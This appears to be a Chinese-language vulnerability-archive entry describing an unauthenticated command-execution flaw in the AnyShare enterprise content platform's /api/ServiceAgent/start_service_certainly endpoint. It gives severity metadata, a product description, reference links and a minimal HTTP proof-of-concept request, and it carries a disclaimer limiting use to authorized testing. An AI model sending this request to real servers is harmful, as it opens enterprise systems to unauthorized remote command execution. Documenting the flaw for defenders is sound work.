---
title: 爱数 AnyShare智能内容管理平台 /api/ServiceAgent/start_service_certainly 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: ''
product: 爱数AnyShare智能内容管理平台
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/_uQ9msKZZ0M8MjULo3HHeis1iG5McQBwXBSJR17GmkIAzkM9d8dfqirnuYdbxTkcstbXEOKJfYRBuBGPL9iUSpF_PbHrceN7RZVXRnlm7RD0WWr1a6zf36h4VqCXPdcZDmxX-UvIhQECu2FqPN7RcYsdnYA9iAw7oAnONQ
references:
- https://www.vulncheck.com/advisories/anyshare-serviceagent-api-unauthenticated-rce
- https://www.sentinelone.com/vulnerability-database/cve-2025-34160/
- https://stack.chaitin.com/vuldb/detail/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://security.zone.ci/secarticles/wx/503889.html
- https://www.gm7.org/archives/43433
- https://rivers.chaitin.cn/vuldb/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://cn-sec.com/archives/4320091.html
- https://cn-sec.com/archives/4238198.html
---

# 爱数 AnyShare智能内容管理平台 /api/ServiceAgent/start_service_certainly 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_uQ9msKZZ0M8MjULo3HHeis1iG5McQBwXBSJR17GmkIAzkM9d8dfqirnuYdbxTkcstbXEOKJfYRBuBGPL9iUSpF_PbHrceN7RZVXRnlm7RD0WWr1a6zf36h4VqCXPdcZDmxX-UvIhQECu2FqPN7RcYsdnYA9iAw7oAnONQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：爱数AnyShare智能内容管理平台
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

爱数 AnyShare 智能内容管理平台是上海爱数信息技术股份有限公司推出的一款企业级统一内容管理平台。该产品以内容管理为核心，提供文档管理、知识管理、内容协作、数据治理等功能，支持企业内外部的内容共享与协作，广泛应用于政府、金融、教育、医疗、制造等行业。AnyShare 采用微服务架构设计，支持多云部署和混合云架构。爱数 AnyShare 智能内容管理平台 /api/ServiceAgent/start_service_certainly 接口存在命令执行漏洞，攻击者可通过该漏洞在服务器端执行任意系统命令，获取服务器权限。

## PoC

```http
POST /api/ServiceAgent/start_service_certainly HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
User-Agent: Mozilla/5.0 (Windows NT 6.3; Trident/7.0; rv 11.0) like Gecko
Accept-Encoding: gzip

["",0]
```

独立文件：[`pocs/2026/2026_爱数-anyshare智能内容管理平台-api-serviceagent-start-service-certainly-命令执行漏洞.http`](../../pocs/2026/2026_爱数-anyshare智能内容管理平台-api-serviceagent-start-service-certainly-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.vulncheck.com/advisories/anyshare-serviceagent-api-unauthenticated-rce
- https://www.sentinelone.com/vulnerability-database/cve-2025-34160/
- https://stack.chaitin.com/vuldb/detail/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://security.zone.ci/secarticles/wx/503889.html
- https://www.gm7.org/archives/43433
- https://rivers.chaitin.cn/vuldb/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://cn-sec.com/archives/4320091.html
- https://cn-sec.com/archives/4238198.html
